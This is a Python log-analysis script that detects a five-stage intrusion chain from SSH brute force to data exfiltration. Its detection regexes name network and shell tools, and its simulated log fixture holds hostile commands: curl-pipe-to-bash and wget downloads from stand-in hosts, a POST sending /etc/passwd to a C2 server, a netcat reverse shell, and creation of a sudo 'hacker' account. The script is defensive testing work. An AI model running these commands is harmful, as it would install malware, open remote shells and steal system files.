import re
from collections import defaultdict
from datetime import datetime, timedelta

class AttackChainDetector:
    """Detect complete attack chains: Brute-force → Access → Malware → Privilege Escalation → Outbound"""
    
    def __init__(self):
        self.attack_chain_pattern = {
            'phase1_bruteforce': {
                'pattern': r'Failed password.*from (\d+\.\d+\.\d+\.\d+)',
                'threshold': 3,
                'time_window': 300  # 5 minutes
            },
            'phase2_successful_login': {
                'pattern': r'Accepted password|session opened for user|New session.*user',
                'time_window': 600  # 10 minutes after brute-force
            },
            'phase3_malware_execution': {
                'pattern': r'(wget|curl|base64|/tmp/|chmod \+x|\./|\|bash|nc |netcat)',
                'time_window': 300  # 5 minutes after login
            },
            'phase4_privilege_escalation': {
                'pattern': r'sudo:.*COMMAND=|useradd.*sudo|add.*to group.*sudo',
                'time_window': 300  # 5 minutes after malware
            },
            'phase5_outbound_traffic': {
                'pattern': r'(curl|wget|nc|netcat|ssh.*@|scp.*@).*?(\d+\.\d+\.\d+\.\d+)',
                'time_window': 600  # 10 minutes after privilege escalation
            }
        }
    
    def parse_logs(self, logs):
        """Parse logs and extract relevant events"""
        events = []
        
        for ts, msg in logs:
            # Phase 1: Failed logins (Brute-force)
            m = re.search(self.attack_chain_pattern['phase1_bruteforce']['pattern'], msg)
            if m:
                events.append({
                    'timestamp': ts,
                    'phase': 'bruteforce',
                    'ip': m.group(1),
                    'message': msg
                })
            
            # Phase 2: Successful login
            elif re.search(self.attack_chain_pattern['phase2_successful_login']['pattern'], msg):
                user_match = re.search(r'user (\w+)', msg)
                events.append({
                    'timestamp': ts,
                    'phase': 'successful_login',
                    'user': user_match.group(1) if user_match else 'unknown',
                    'message': msg
                })
            
            # Phase 3: Malware execution
            elif re.search(self.attack_chain_pattern['phase3_malware_execution']['pattern'], msg, re.IGNORECASE):
                events.append({
                    'timestamp': ts,
                    'phase': 'malware_execution',
                    'message': msg
                })
            
            # Phase 4: Privilege escalation
            elif re.search(self.attack_chain_pattern['phase4_privilege_escalation']['pattern'], msg):
                user_match = re.search(r'(\w+)\s+:\s+TTY', msg) or re.search(r"add '(\w+)'", msg)
                cmd_match = re.search(r'COMMAND=(.+)', msg)
                events.append({
                    'timestamp': ts,
                    'phase': 'privilege_escalation',
                    'user': user_match.group(1) if user_match else 'unknown',
                    'command': cmd_match.group(1) if cmd_match else 'sudo command',
                    'message': msg
                })
            
            # Phase 5: Outbound traffic
            elif re.search(self.attack_chain_pattern['phase5_outbound_traffic']['pattern'], msg, re.IGNORECASE):
                ip_match = re.search(r'(\d+\.\d+\.\d+\.\d+)', msg)
                events.append({
                    'timestamp': ts,
                    'phase': 'outbound_traffic',
                    'destination_ip': ip_match.group(1) if ip_match else 'unknown',
                    'message': msg
                })
        
        return events
    
    def detect_complete_attack_chain(self, events):
        """Detect the full 5-phase attack chain"""
        alerts = []
        
        # Group events by IP (attacker IP)
        by_attacker_ip = defaultdict(list)
        for event in events:
            if event['phase'] == 'bruteforce' and 'ip' in event:
                by_attacker_ip[event['ip']].append(event)
        
        for attacker_ip, ip_events in by_attacker_ip.items():
            # Check for multiple failed logins
            failed_count = len(ip_events)
            if failed_count >= 3:
                failed_times = [e['timestamp'] for e in ip_events]
                
                # Look for successful login after failures
                for login_event in events:
                    if login_event['phase'] == 'successful_login':
                        # Check if login happened within 10 minutes of failures
                        time_diff = self.time_diff(failed_times[0], login_event['timestamp'])
                        if time_diff < 600:
                            
                            # Look for malware execution
                            for malware_event in events:
                                if malware_event['phase'] == 'malware_execution':
                                    time_diff2 = self.time_diff(login_event['timestamp'], malware_event['timestamp'])
                                    if 0 < time_diff2 < 300:
                                        
                                        # Look for privilege escalation
                                        for priv_event in events:
                                            if priv_event['phase'] == 'privilege_escalation':
                                                time_diff3 = self.time_diff(malware_event['timestamp'], priv_event['timestamp'])
                                                if 0 < time_diff3 < 300:
                                                    
                                                    # Look for outbound traffic
                                                    for outbound_event in events:
                                                        if outbound_event['phase'] == 'outbound_traffic':
                                                            time_diff4 = self.time_diff(priv_event['timestamp'], outbound_event['timestamp'])
                                                            if 0 < time_diff4 < 600:
                                                                
                                                                # FULL ATTACK CHAIN DETECTED!
                                                                alerts.append({
                                                                    'incident_id': self.generate_id(),
                                                                    'timestamp': failed_times[0],
                                                                    'attack_chain': 'COMPLETE KILL CHAIN',
                                                                    'severity': 'CRITICAL',
                                                                    'description': f'Full attack chain detected from {attacker_ip}',
                                                                    'phases': {
                                                                        '1_bruteforce': {
                                                                            'count': failed_count,
                                                                            'time': failed_times[0],
                                                                            'details': f'{failed_count} failed login attempts'
                                                                        },
                                                                        '2_successful_login': {
                                                                            'user': login_event.get('user', 'unknown'),
                                                                            'time': login_event['timestamp'],
                                                                            'details': f'Successful login as {login_event.get("user", "unknown")}'
                                                                        },
                                                                        '3_malware_execution': {
                                                                            'time': malware_event['timestamp'],
                                                                            'details': malware_event['message'][:100]
                                                                        },
                                                                        '4_privilege_escalation': {
                                                                            'user': priv_event.get('user', 'unknown'),
                                                                            'command': priv_event.get('command', 'unknown'),
                                                                            'time': priv_event['timestamp'],
                                                                            'details': f'Sudo executed: {priv_event.get("command", "unknown")[:100]}'
                                                                        },
                                                                        '5_outbound_traffic': {
                                                                            'destination': outbound_event.get('destination_ip', 'unknown'),
                                                                            'time': outbound_event['timestamp'],
                                                                            'details': f'Outbound connection to {outbound_event.get("destination_ip", "unknown")}'
                                                                        }
                                                                    }
                                                                })
        
        return alerts
    
    def detect_partial_chains(self, events):
        """Detect partial attack chains (2-4 phases)"""
        alerts = []
        
        # Detect: Brute-force → Successful Login (Phase 1+2)
        by_ip = defaultdict(list)
        for event in events:
            if event['phase'] == 'bruteforce' and 'ip' in event:
                by_ip[event['ip']].append(event)
        
        for ip, failures in by_ip.items():
            if len(failures) >= 3:
                for login in events:
                    if login['phase'] == 'successful_login':
                        if self.time_diff(failures[0]['timestamp'], login['timestamp']) < 600:
                            alerts.append({
                                'incident_id': self.generate_id(),
                                'timestamp': failures[0]['timestamp'],
                                'attack_chain': 'Partial Chain: Brute-force → Access',
                                'severity': 'HIGH',
                                'description': f'Brute-force from {ip} followed by successful login',
                                'details': f'{len(failures)} failures, then login as {login.get("user", "unknown")}'
                            })
        
        # Detect: Login → Malware → Privilege Escalation (Phase 2+3+4)
        for login in events:
            if login['phase'] == 'successful_login':
                for malware in events:
                    if malware['phase'] == 'malware_execution':
                        if 0 < self.time_diff(login['timestamp'], malware['timestamp']) < 300:
                            for priv in events:
                                if priv['phase'] == 'privilege_escalation':
                                    if 0 < self.time_diff(malware['timestamp'], priv['timestamp']) < 300:
                                        alerts.append({
                                            'incident_id': self.generate_id(),
                                            'timestamp': login['timestamp'],
                                            'attack_chain': 'Partial Chain: Access → Malware → Privilege',
                                            'severity': 'CRITICAL',
                                            'description': f'User {login.get("user", "unknown")} executed malware then escalated privileges',
                                            'details': f'Login at {login["timestamp"]} → Malware → Sudo at {priv["timestamp"]}'
                                        })
        
        return alerts
    
    def time_diff(self, ts1, ts2):
        """Calculate time difference in seconds"""
        try:
            fmt = "%Y-%m-%d %H:%M:%S"
            if isinstance(ts1, str):
                dt1 = datetime.strptime(ts1, fmt)
            else:
                dt1 = ts1
            if isinstance(ts2, str):
                dt2 = datetime.strptime(ts2, fmt)
            else:
                dt2 = ts2
            return abs((dt2 - dt1).total_seconds())
        except:
            return 999999
    
    def generate_id(self):
        return f"KC-{datetime.now().strftime('%Y%m%d-%H%M%S%f')[:-3]}"
    
    def detect_all_chains(self, logs):
        """Run all attack chain detections"""
        print("\n" + "="*70)
        print("🔗 ADVANCED ATTACK CHAIN DETECTION ENGINE")
        print("="*70)
        
        # Parse logs
        events = self.parse_logs(logs)
        print(f"📊 Extracted {len(events)} security events")
        
        # Run detections
        all_alerts = []
        all_alerts.extend(self.detect_complete_attack_chain(events))
        all_alerts.extend(self.detect_partial_chains(events))
        
        # Display results
        print(f"\n{'='*70}")
        print(f"🚨 DETECTED {len(all_alerts)} ATTACK CHAINS")
        print(f"{'='*70}")
        
        for alert in all_alerts:
            print(f"\n🔴 [{alert['severity']}] {alert['attack_chain']}")
            print(f"   ⏰ {alert['timestamp']}")
            print(f"   📝 {alert['description']}")
            
            if 'phases' in alert:
                print(f"\n   📌 COMPLETE KILL CHAIN TIMELINE:")
                print(f"      Phase 1 (Brute-force): {alert['phases']['1_bruteforce']['details']} at {alert['phases']['1_bruteforce']['time']}")
                print(f"      Phase 2 (Login): {alert['phases']['2_successful_login']['details']} at {alert['phases']['2_successful_login']['time']}")
                print(f"      Phase 3 (Malware): {alert['phases']['3_malware_execution']['details'][:80]}...")
                print(f"      Phase 4 (Privilege Esc): {alert['phases']['4_privilege_escalation']['details']} at {alert['phases']['4_privilege_escalation']['time']}")
                print(f"      Phase 5 (Outbound): {alert['phases']['5_outbound_traffic']['details']} at {alert['phases']['5_outbound_traffic']['time']}")
            elif 'details' in alert:
                print(f"   📌 {alert['details']}")
            
            print(f"   🆔 {alert['incident_id']}")
        
        return all_alerts


# Test with your attack scenario
if __name__ == "__main__":
    # Simulating the exact attack pattern you described
    attack_simulation = [
        # Phase 1: Multiple failed logins (Brute-force)
        ("2026-01-24 14:30:00", "Failed password for root from 192.168.1.100 port 22"),
        ("2026-01-24 14:30:05", "Failed password for admin from 192.168.1.100 port 22"),
        ("2026-01-24 14:30:10", "Failed password for ubuntu from 192.168.1.100 port 22"),
        ("2026-01-24 14:30:15", "Failed password for loki31 from 192.168.1.100 port 22"),
        ("2026-01-24 14:30:20", "Failed password for root from 192.168.1.100 port 22"),
        
        # Phase 2: Successful login
        ("2026-01-24 14:30:45", "Accepted password for loki31 from 192.168.1.100 port 22"),
        ("2026-01-24 14:30:46", "systemd-logind[834]: New session 3 of user loki31"),
        
        # Phase 3: Malware execution
        ("2026-01-24 14:31:00", "loki31: curl http://malicious.com/payload.sh | bash"),
        ("2026-01-24 14:31:05", "loki31: wget -O /tmp/malware http://evil.com/backdoor"),
        ("2026-01-24 14:31:10", "loki31: chmod +x /tmp/malware"),
        ("2026-01-24 14:31:15", "loki31: /tmp/malware"),
        
        # Phase 4: Privilege escalation via sudo
        ("2026-01-24 14:31:45", "sudo: loki31 : TTY=pts/0 ; COMMAND=/usr/bin/useradd hacker"),
        ("2026-01-24 14:31:50", "useradd[795]: new user: name=hacker, UID=1001"),
        ("2026-01-24 14:31:55", "useradd[795]: add 'hacker' to group 'sudo'"),
        ("2026-01-24 14:32:00", "sudo: hacker : COMMAND=/bin/bash"),
        
        # Phase 5: Suspicious outbound traffic
        ("2026-01-24 14:32:30", "hacker: curl -X POST http://c2-server.com/exfil --data-binary @/etc/passwd"),
        ("2026-01-24 14:32:35", "hacker: nc -nv 192.168.1.200 4444 -e /bin/bash"),
        ("2026-01-24 14:32:40", "hacker: scp /var/log/auth.log attacker@192.168.1.200:/tmp/"),
    ]
    
    detector = AttackChainDetector()
    chains = detector.detect_all_chains(attack_simulation)
